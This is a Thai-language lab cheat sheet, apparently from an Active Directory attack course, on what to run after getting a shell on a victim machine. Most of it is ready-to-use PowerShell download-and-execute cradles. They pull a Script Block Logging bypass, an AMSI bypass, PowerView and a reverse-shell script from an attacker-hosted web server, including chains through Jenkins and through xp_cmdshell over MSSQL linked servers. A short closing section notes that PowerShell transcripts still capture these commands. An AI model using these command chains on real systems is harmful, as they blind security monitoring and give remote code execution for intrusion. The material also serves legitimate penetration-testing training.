### 📋 สถานการณ์ที่ใช้จริงในแล็บ

#### สถานการณ์ที่ 1: มี PowerShell session ปกติในมือ

ใช้เมื่อ: ได้ shell บนเครื่องเหยื่อแล้ว และอยากรัน PowerView หรือ tool อื่นๆ

```powershell
# ขั้นที่ 1: ปิดกล้องก่อน
iex (New-Object System.NET.WebClient).DownloadString('http://172.16.100.X/sbloggingbypass.txt')

# ขั้นที่ 2: ทำให้ยามตาบอด
iex (New-Object System.NET.WebClient).DownloadString('http://172.16.100.X/Amsi-Byp.txt')

# ขั้นที่ 3: รัน tool ที่ต้องการได้เลย
iex (New-Object System.NET.WebClient).DownloadString('http://172.16.100.X/PowerView.ps1')
```

#### สถานการณ์ที่ 2: ยิงจาก Jenkins (CI/CD abuse)

ใช้เมื่อ: ได้ reverse shell ผ่าน Jenkins ซึ่งเป็น environment ที่ควบคุมได้ยาก

```powershell
# รวมทุกอย่างในบรรทัดเดียว ใส่ใน download-execute cradle
iex (iwr -UseBasicParsing http://172.16.100.X/sbloggingbypass.txt)
iex (iwr -UseBasicParsing http://172.16.100.X/Amsi-Byp.txt)
iex (iwr -UseBasicParsing http://172.16.100.X/Invoke-PowerShellTcpEx.ps1)
```

#### สถานการณ์ที่ 3: ยิงผ่าน MSSQL Link (SQL Server abuse)

ใช้เมื่อ: exploit SQL Server linked servers แล้วอยากได้ reverse shell กลับมา

```powershell
Get-SQLServerLinkCrawl -Instance dcorp-mssql -Query 'exec master..xp_cmdshell 
''powershell -c "iex (iwr -UseBasicParsing http://172.16.100.x/sbloggingbypass.txt);
iex (iwr -UseBasicParsing http://172.16.100.x/Amsi-Byp.txt);
iex (iwr -UseBasicParsing http://172.16.100.x/Invoke-PowerShellTcpEx.ps1)"''' 
-QueryTarget eu-sqlx
```

---

### 🎯 สรุปกฎ ง่ายๆ จำแค่นี้

> **"ทุกครั้งที่ได้ shell บนเครื่องใหม่ → sblogging ก่อน → AMSI ต่อ → ค่อยรัน tool"**

เปรียบเหมือนเข้าบ้านคนอื่น: ปิดสัญญาณกันขโมยก่อน → ปิดไฟหน้าบ้านก่อน → ค่อยเดินเข้าบ้าน

---

### 💡 เทคนิคเพิ่มเติมที่ทำให้ชีวิตง่ายขึ้น

**1. Host ไฟล์จาก student VM ด้วย HTTP Server**

ต้องเปิด web server บน student VM ก่อนเสมอ เพื่อให้เครื่องเหยื่อมาดึงไฟล์ได้:

powershell

```powershell
# บน student VM ของเรา
cd C:\AD\Tools
python -m http.server 80
# หรือใช้ HFS (HTTP File Server) ที่มีใน C:\AD\Tools
```

**2. ใส่ bypass ใน download cradle เดียวกันเลย**

แทนที่จะรันทีละบรรทัด ให้ chain ทุกอย่างใน 1 คำสั่ง ประหยัดเวลาและลด noise:

powershell

```powershell
powershell -c "iex (iwr http://172.16.100.X/sbloggingbypass.txt -UseBasicParsing);iex (iwr http://172.16.100.X/Amsi-Byp.txt -UseBasicParsing);iex (iwr http://172.16.100.X/PowerView.ps1 -UseBasicParsing)"
```

**3. ข้อจำกัดที่ต้องรู้ — PowerShell Transcripts**

เอกสารบอกชัดว่า: `sbloggingbypass.txt` จะ bypass ได้แค่ **Script Block Logging** แต่ **PowerShell Transcript** (บันทึกแบบ full text) ยัง **bypass ไม่ได้** ถ้าองค์กรเปิด Transcript ไว้ ยังอาจเห็น command เราได้อยู่